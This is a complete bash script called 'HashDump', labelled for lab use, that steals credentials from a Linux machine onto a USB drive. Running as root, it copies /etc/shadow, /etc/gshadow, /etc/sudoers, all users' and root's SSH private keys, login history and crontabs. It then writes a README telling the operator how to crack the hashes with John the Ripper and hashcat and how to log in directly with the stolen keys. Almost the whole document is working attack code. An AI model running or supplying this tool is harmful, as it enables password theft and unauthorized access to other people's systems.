#!/bin/bash

# ===============================
# ██╗    ██╗███████╗██╗   ██╗██╗████████╗███████╗ ██████╗ 
# ██║    ██║██╔════╝██║   ██║██║╚══██╔══╝██╔════╝██╔════╝ 
# ██║ █╗ ██║███████╗██║   ██║██║   ██║   ███████╗███████╗
# ██║███╗██║╚════██║██║   ██║██║   ██║   ╚════██║██╔═══██╗
# ╚███╔███╔╝███████║╚██████╔╝██║   ██║   ███████║╚██████╔╝
#  ╚══╝╚══╝ ╚══════╝ ╚═════╝ ╚═╝   ╚═╝   ╚══════╝ ╚═════╝ 
#                                                           
# ===============================
# HashDump v1.0
# Wsuits6 Hash Dump Tool (Lab Use Only)
# ===============================

# ---- Colors ----
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

# ---- Check for root ----
if [ "$EUID" -ne 0 ]; then
    echo -e "${RED}[!] This script must be run as root${NC}"
    echo -e "${YELLOW}[*] Relaunching with sudo...${NC}"
    sudo "$0" "$@"
    exit $?
fi

# ---- Configuration ----
USB_LABEL="Hsociety"
MAIN_FOLDER="HashDumps"

# ---- Detect USB Drive by Label ----
echo -e "${YELLOW}[*] Searching for USB drive labeled '$USB_LABEL'...${NC}"
USB_DRIVE=$(lsblk -o MOUNTPOINT,LABEL | grep "$USB_LABEL" | awk '{print $1}')

if [ -z "$USB_DRIVE" ]; then
    echo -e "${RED}[ERROR] USB with label '$USB_LABEL' not found.${NC}"
    read -p "Press Enter to exit..."
    exit 1
fi

echo -e "${GREEN}[+] Found USB drive at: $USB_DRIVE${NC}"

# ---- Get Hostname and Timestamp ----
PC_NAME=$(hostname)
DATETIME=$(date +"%Y-%m-%d_%H-%M-%S")

# ---- Create Output Directory ----
OUTPUT_DIR="$USB_DRIVE/$MAIN_FOLDER/${PC_NAME}_$DATETIME"
mkdir -p "$OUTPUT_DIR"

echo -e "${GREEN}[+] Output directory created at: $OUTPUT_DIR${NC}"

# ---- Dump /etc/shadow and /etc/passwd ----
echo -e "${YELLOW}[+] Copying /etc/shadow and /etc/passwd...${NC}"

if [ -f /etc/shadow ]; then
    cp /etc/shadow "$OUTPUT_DIR/shadow" 2>/dev/null
    if [ $? -eq 0 ]; then
        echo -e "${GREEN}  ✓ /etc/shadow copied${NC}"
    else
        echo -e "${RED}  ✗ Failed to copy /etc/shadow${NC}"
    fi
else
    echo -e "${RED}  ✗ /etc/shadow not found${NC}"
fi

if [ -f /etc/passwd ]; then
    cp /etc/passwd "$OUTPUT_DIR/passwd" 2>/dev/null
    echo -e "${GREEN}  ✓ /etc/passwd copied${NC}"
else
    echo -e "${RED}  ✗ /etc/passwd not found${NC}"
fi

# ---- Dump /etc/gshadow (group passwords) ----
if [ -f /etc/gshadow ]; then
    cp /etc/gshadow "$OUTPUT_DIR/gshadow" 2>/dev/null
    echo -e "${GREEN}  ✓ /etc/gshadow copied${NC}"
fi

# ---- Dump sudoers info ----
echo -e "${YELLOW}[+] Extracting sudoers information...${NC}"
if [ -f /etc/sudoers ]; then
    cp /etc/sudoers "$OUTPUT_DIR/sudoers" 2>/dev/null
    echo -e "${GREEN}  ✓ /etc/sudoers copied${NC}"
fi

# List users in sudo group
getent group sudo > "$OUTPUT_DIR/sudo_users.txt" 2>/dev/null
getent group wheel >> "$OUTPUT_DIR/sudo_users.txt" 2>/dev/null
echo -e "${GREEN}  ✓ Sudo users listed${NC}"

# ---- SSH Keys (if any) ----
echo -e "${YELLOW}[+] Searching for SSH keys...${NC}"
SSH_DIR="$OUTPUT_DIR/ssh_keys"
mkdir -p "$SSH_DIR"

for user_home in /home/*; do
    if [ -d "$user_home/.ssh" ]; then
        username=$(basename "$user_home")
        mkdir -p "$SSH_DIR/$username"
        cp -r "$user_home/.ssh"/* "$SSH_DIR/$username/" 2>/dev/null
        echo -e "${GREEN}  ✓ SSH keys found for: $username${NC}"
    fi
done

# Root SSH keys
if [ -d /root/.ssh ]; then
    mkdir -p "$SSH_DIR/root"
    cp -r /root/.ssh/* "$SSH_DIR/root/" 2>/dev/null
    echo -e "${GREEN}  ✓ SSH keys found for: root${NC}"
fi

# ---- Additional System Info ----
echo -e "${YELLOW}[+] Collecting additional system information...${NC}"

# Logged in users
who > "$OUTPUT_DIR/logged_in_users.txt"
last -n 50 > "$OUTPUT_DIR/login_history.txt"

# User list with shells
cat /etc/passwd | grep -v nologin | grep -v false > "$OUTPUT_DIR/users_with_shells.txt"

# Cron jobs
crontab -l > "$OUTPUT_DIR/root_crontab.txt" 2>/dev/null
for user_home in /home/*; do
    username=$(basename "$user_home")
    sudo -u "$username" crontab -l > "$OUTPUT_DIR/${username}_crontab.txt" 2>/dev/null
done

echo -e "${GREEN}  ✓ System info collected${NC}"

# ---- Create summary ----
cat > "$OUTPUT_DIR/README.txt" << EOF
HashDump - Linux Credential Extraction
======================================
Hostname: $PC_NAME
Timestamp: $DATETIME
User: $(whoami)

Files Collected:
- shadow: Password hashes
- passwd: User account info
- gshadow: Group passwords
- sudoers: Sudo configuration
- sudo_users.txt: Users with sudo access
- ssh_keys/: SSH private keys by user
- logged_in_users.txt: Currently logged in users
- login_history.txt: Recent login history
- users_with_shells.txt: Users with login shells
- *_crontab.txt: Scheduled tasks

Post-Processing:
================
# Crack shadow hashes with John the Ripper:
unshadow passwd shadow > combined.txt
john combined.txt

# Or use hashcat:
hashcat -m 1800 shadow wordlist.txt

# SSH keys can be used directly:
ssh -i ssh_keys/username/id_rsa user@host

WARNING: This data is highly sensitive. Handle appropriately.
EOF

# ---- Finish ----
echo ""
echo -e "${GREEN}[!] Hash dump complete!${NC}"
echo -e "${GREEN}[+] Files saved to: $OUTPUT_DIR${NC}"
echo -e "${YELLOW}[*] Process hashes with john, hashcat, or other tools${NC}"
echo ""
read -p "Press Enter to exit..."